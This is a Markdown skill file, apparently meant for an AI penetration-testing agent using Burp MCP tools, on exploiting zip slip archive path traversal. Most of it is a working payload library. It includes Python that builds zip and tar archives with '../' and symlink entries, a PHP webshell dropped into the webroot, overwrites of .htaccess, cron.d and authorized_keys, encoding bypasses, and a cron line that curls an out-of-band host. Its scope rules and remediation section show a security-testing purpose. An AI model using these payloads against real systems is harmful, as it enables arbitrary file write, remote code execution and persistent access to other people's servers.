---
skill: zip-slip
name: Zip Slip Testing
version: 1.0.0
category: file
severity: critical
owasp: [A01:2021, A03:2021]
cwe: [CWE-22, CWE-23]
tags: [vapt, file, zip, extraction, traversal, rce]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, upload_endpoints, test_user]
outputs: [findings.json, poc/, evidence/]
---

# Zip Slip

## Purpose
Detect zip slip — archive extraction writes files outside the
intended directory via `../` in entry names. Leads to arbitrary
file write, overwriting config / source / webshells.

## When to Use
- Any archive upload (`.zip`, `.tar`, `.tar.gz`, `.tgz`, `.rar`,
  `.7z`, `.jar`, `.war`, `.apk`, `.ipa`, `.docx`, `.xlsx`, `.pptx`).
- Any endpoint that extracts archives.
- Backup / restore endpoints.
- Import endpoints.
- Plugin / theme installers.
- Container image imports (Docker, OCI).

## Preconditions & Signals
- Endpoint accepts `.zip` / `.tar` / `.gz` / `.jar` / etc.
- Endpoint extracts archives (deployment, import, theme install,
  backup restore).
- Response may contain extracted file list.
- Extraction directory is known or guessable (`/var/www/html/uploads/`).

## Agent Workflow
1. **Identify archive-accepting endpoints** — via
   `get_proxy_history` + `get_sitemap`. Look for:
   - Upload with `application/zip`, `application/x-tar`,
     `application/gzip`, `application/x-gzip`, `application/java-archive`,
     `application/octet-stream`
   - `Import`, `Restore`, `Deploy`, `Install`, `Extract` endpoints
2. **Baseline** — upload a benign zip with normal files; verify
   extraction.
3. **Craft zip with traversal entry**:
   - Entry name: `../../test.txt` (content: marker).
   - Upload → does server extract?
4. **Verify write** — read `/var/www/../test.txt` (via traversal or
   direct) to confirm.
5. **Escalate**:
   - Write webshell: `../../var/www/html/shell.php`
   - Write `.htaccess`: `../../var/www/html/.htaccess`
   - Overwrite existing files: `../../etc/passwd` (careful — DoS
     risk; do NOT)
   - Overwrite app config: `../../config/app.properties`
   - Overwrite cron: `../../etc/cron.d/evil`
6. **Test absolute path** — entry ` /etc/passwd` (leading slash).
7. **Test symlink entry** — zip entry with symlink to `/etc/passwd`,
   followed by entry that writes through symlink.
8. **Test Windows separators** — `..\..\test.txt`.
9. **Test alternate encodings**:
   - `..%2f..%2ftest.txt` (zip entries are raw bytes, but apps may
     decode)
   - `..%c0%af..%c0%aftest.txt` (overlong UTF-8)
   - `..%ef%bc%8f..%ef%bc%8ftest.txt` (fullwidth)
   - `....//....//test.txt` (doubled)
10. **Test tar variants**:
    - `.tar`, `.tar.gz`, `.tgz`, `.tar.bz2`, `.tar.xz`
    - Tar with symlink entries.
11. **Test other archive formats**:
    - `.jar` — Java zip format
    - `.war` — Java web archive
    - `.apk` — Android (zip)
    - `.ipa` — iOS (zip)
    - `.nupkg` — NuGet (zip)
    - `.whl` — Python (zip)
    - `.gem` — Ruby (tar)
12. **Test nested archives** — zip inside zip (some extractors
    recurse).
13. **Confirm** — file written outside extraction directory.
14. **Escalate to RCE** — write webshell to webroot, execute.
15. **Evidence** — upload request, extracted file location, read-back
    or execution proof.

## Payload Library

**Basic zip with traversal**
```
Create zip:
  entry name: "../../test.txt"
  content: "WRITE_PROOF_<random>"

Upload → extracted → check /var/www/../test.txt or /tmp/test.txt
```

**Using Python to build zip with traversal**
```python
import zipfile
with zipfile.ZipFile("evil.zip", "w") as z:
    z.writestr("../../test.txt", "WRITE_PROOF_123")
    z.writestr("../../var/www/html/shell.php", "<?php system($_GET['c']); ?>")
```

**Using `zip` CLI (does not support traversal by default)**
```
# Use Python or `zipfile` for traversal entries (zip CLI strips `..`)
# Alternatively, manually craft zip or use `evilarc`:
evilarc.py --depth 8 --os unix --payload shell.php
```

**Common depth for webroot write**
```
../../../../tmp/test.txt
../../../../var/www/html/shell.php
../../../../var/www/html/uploads/shell.php
../../../../app/shell.php
../../../../etc/cron.d/evil
../../../../etc/passwd  (DO NOT — DoS)
../../../../etc/hosts
../../../../home/user/.ssh/authorized_keys
```

**Windows paths in zip**
```
..\..\test.txt
..\..\inetpub\wwwroot\shell.aspx
..\..\Windows\win.ini
..%5c..%5ctest.txt
```

**Tar with traversal**
```python
import tarfile, io

def add_tar_member(tar, name, content):
    data = content.encode()
    info = tarfile.TarInfo(name=name)
    info.size = len(data)
    tar.addfile(info, io.BytesIO(data))

with tarfile.open("evil.tar", "w") as tar:
    add_tar_member(tar, "../../test.txt", "WRITE_PROOF")
    add_tar_member(tar, "../../var/www/html/shell.php", "<?php system($_GET['c']); ?>")
```

**Tar.gz with traversal**
```
Same as above, then gzip the tar file.
```

**Symlink traversal (zip — needs special zip)**
```python
import zipfile
with zipfile.ZipFile("evil.zip", "w") as z:
    z.writestr("link", "")           # symlink entry (need to set external_attr)
    # Modify external_attr to indicate symlink
    # Then next entry: link/../../etc/passwd → writes through symlink
```
(The idea: extractor creates symlink `link → /etc/passwd`, then
`link/file` writes through symlink.)

**Symlink via tar (easier)**
```python
import tarfile, io

with tarfile.open("evil.tar", "w") as tar:
    # Symlink entry
    info = tarfile.TarInfo(name="link")
    info.type = tarfile.SYMTYPE
    info.linkname = "/etc/passwd"
    tar.addfile(info)
    # File through symlink
    data = b"evil"
    info2 = tarfile.TarInfo(name="link/file")
    info2.size = len(data)
    tar.addfile(info2, io.BytesIO(data))
```

**`.jar` with traversal (Java-specific)**
```
Java jar is a zip. Entries with traversal are extracted to
`-Djava.io.tmpdir` or other dir if vulnerable.
```
(Same zip structure as basic.)

**`.war` (Java web archive) with traversal**
```
war file upload to Tomcat → extracted to webapps/ → traversal
overwrites other webapps.
```

**`.whl` (Python wheel) with traversal**
```
Same zip structure.
```

**`.docx` / `.xlsx` with traversal**
```
docx/xlsx are zip. Office-specific extraction may follow entries.
Cross-ref 76-malicious-file-upload.
```

**Alternate encodings**
```
..%2f..%2ftest.txt
..%c0%af..%c0%aftest.txt
..%ef%bc%8f..%ef%bc%8ftest.txt
..%e0%80%af..%e0%80%aftest.txt
....//....//test.txt
....\\....\\test.txt
```

**Nested archive**
```
evil.zip contains inner.zip which contains traversal entries.
```

**Zip bomb (DoS — do NOT trigger)**
```
Small zip (KB) expands to huge files (GB) → DoS.
```
(Report as potential, do not demonstrate.)

**Absolute path in zip**
```
/etc/passwd     (leading /)
C:\Windows\win.ini
```

**Overwrite existing file (careful — DoS)**
```
../../var/www/html/index.php  (overwriting app = DoS, do NOT)
../../var/www/html/.htaccess   (may cause RCE or DoS)
```
(Only write to new paths for safety.)

**Write webshell to webroot (RCE escalation)**
```
../../var/www/html/shell.php   → content: <?php system($_GET['c']); ?>
```
Then: `GET /shell.php?c=id` → RCE.

**Write `.htaccess` to enable execution**
```
../../var/www/html/.htaccess   → content: AddType application/x-httpd-php .jpg
```
Upload shell.jpg with PHP body → executes.

**Write `authorized_keys` (SSH)**
```
../../home/<app_user>/.ssh/authorized_keys   → attacker key
```
(App user's home must be writable.)

**Write to `cron.d`**
```
../../etc/cron.d/evil   → content: * * * * * root curl http://COLLAB/$(id)
```
(Requires root extraction process.)

**Write to `/tmp/` for later pickup**
```
../../tmp/pwn.txt
```
(Safe proof.)

**Using `evilarc.py` (tool)**
```bash
python evilarc.py --depth 8 --os unix shell.php
```
(Automatically prepends `../`).

**Using `evilarc` for .tar**
```bash
python evilarc.py --depth 8 --os unix -f evil.tar shell.php
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Traversal entry extracted outside target dir | Zip slip confirmed |
| Temp file readable at expected path | Confirmed |
| Webshell written → executes | RCE confirmed |
| `.htaccess` written → `.jpg` executes | RCE confirmed |
| `authorized_keys` written → SSH | RCE confirmed |

## False Positives
- Extractor sanitises entry names.
- Extractor rejects traversal entries (throws error).
- Extractor drops symlinks.
- File written but to sandboxed directory.
- File written but outside reach (tmp cleared).
- WAF blocks.

## Burp MCP Hooks
- `set_active_editor_contents` for building multipart zip uploads.
- `send_http1_request` for upload.
- `get_proxy_history` to compare baseline vs traversal uploads.
- `send_burp_collaborator` for OOB (write a file that triggers
  callback when executed).
- `get_burp_collaborator_interactions` to confirm.
- Note: zip creation is offline — you upload the crafted zip. The
  MCP tools help with the upload and verification.

## Reporting
Endpoint, zip structure, technique (traversal entry / symlink /
nested), target path, content written, proof (read-back or RCE),
impact (arbitrary write / RCE), CVSS (critical).

## Remediation
- Extract archives with strict entry-name validation:
  - Reject entries containing `..`.
  - Reject absolute paths.
  - Resolve each entry against base dir; reject if outside.
  - Reject symlink entries.
- Use a safe extraction library:
  - Java: `ZipFile` with canonical path check.
  - Python: `zipfile.ZipFile.extract()` with manual path check.
  - Node: `adm-zip` + manual check (or use `yauzl`).
  - Use `unzip` with `-j` (junk paths) option.
- Disallow nested archives (or extract to isolated dir).
- Run extraction as unprivileged user in sandbox.
- Restrict write permissions to extraction directory.
- Never extract to paths outside controlled dir.
- Log archive contents before extraction.
- Add decompression ratio limits (zip bomb protection).

## Safety & Rules
- Authorized scope only.
- Use test account.
- **Do not overwrite** existing app files (`index.php`, `.htaccess`,
  `config.yml`) — that's DoS.
- **Do not** write to `/etc/passwd`, `/etc/shadow`, `/etc/cron.d/`
  on real servers.
- **Do not** create symlink to sensitive files.
- Use `/tmp/test_<random>.txt` for write proof.
- Stop at proof of write.
- For RCE proof, use `id` output only.
- Clean up written files (webshells).
- Log every request.

## References
- Snyk: "Zip Slip Vulnerability"
- CWE-22 / CWE-23
- "Zip Slip" research (Snyk)
- `evilarc.py` tool

## Card

```markdown
---
skill: zip-slip
card: true
full: full/86-zip-slip.md
severity: critical
---
# Zip Slip — Card

## Purpose
Zip extraction writes files outside target via `../` entries → RCE.

## Load when
- Any archive upload (`.zip`, `.tar`, `.tar.gz`, `.jar`, `.war`)
- Backup/restore endpoints
- Import endpoints

## Signals
- Upload accepts zip → extraction happens
- Response lists extracted files
- Extraction dir reachable (webroot, /tmp)

## Top payloads
| Goal | Payload |
|---|---|
| Temp write | zip entry `../../tmp/test.txt` |
| Webshell | zip entry `../../var/www/html/shell.php` |
| `.htaccess` | zip entry `../../var/www/html/.htaccess` |
| Symlink | tar with `link` → `/etc/passwd` + `link/file` |

## Tools to craft zip
- `evilarc.py --depth 8 --os unix shell.php`
- Python `zipfile` with `../../` entries
- Python `tarfile` with `SYMTYPE` + traversal

## MCP tools
`set_active_editor_contents` (multipart), `send_http1_request`,
`send_burp_collaborator` (OOB).

## Confirmed when
- Temp file readable at expected location
- Webshell executes `id`

## Load full skill for
- Tar/tgz/jar/whl variants
- Symlink chaining
- Nested archive
- Encoding bypasses

## Cross-refs
- Traversal → `80` · Arbitrary write → `84`
- Upload → `75`/`76`
```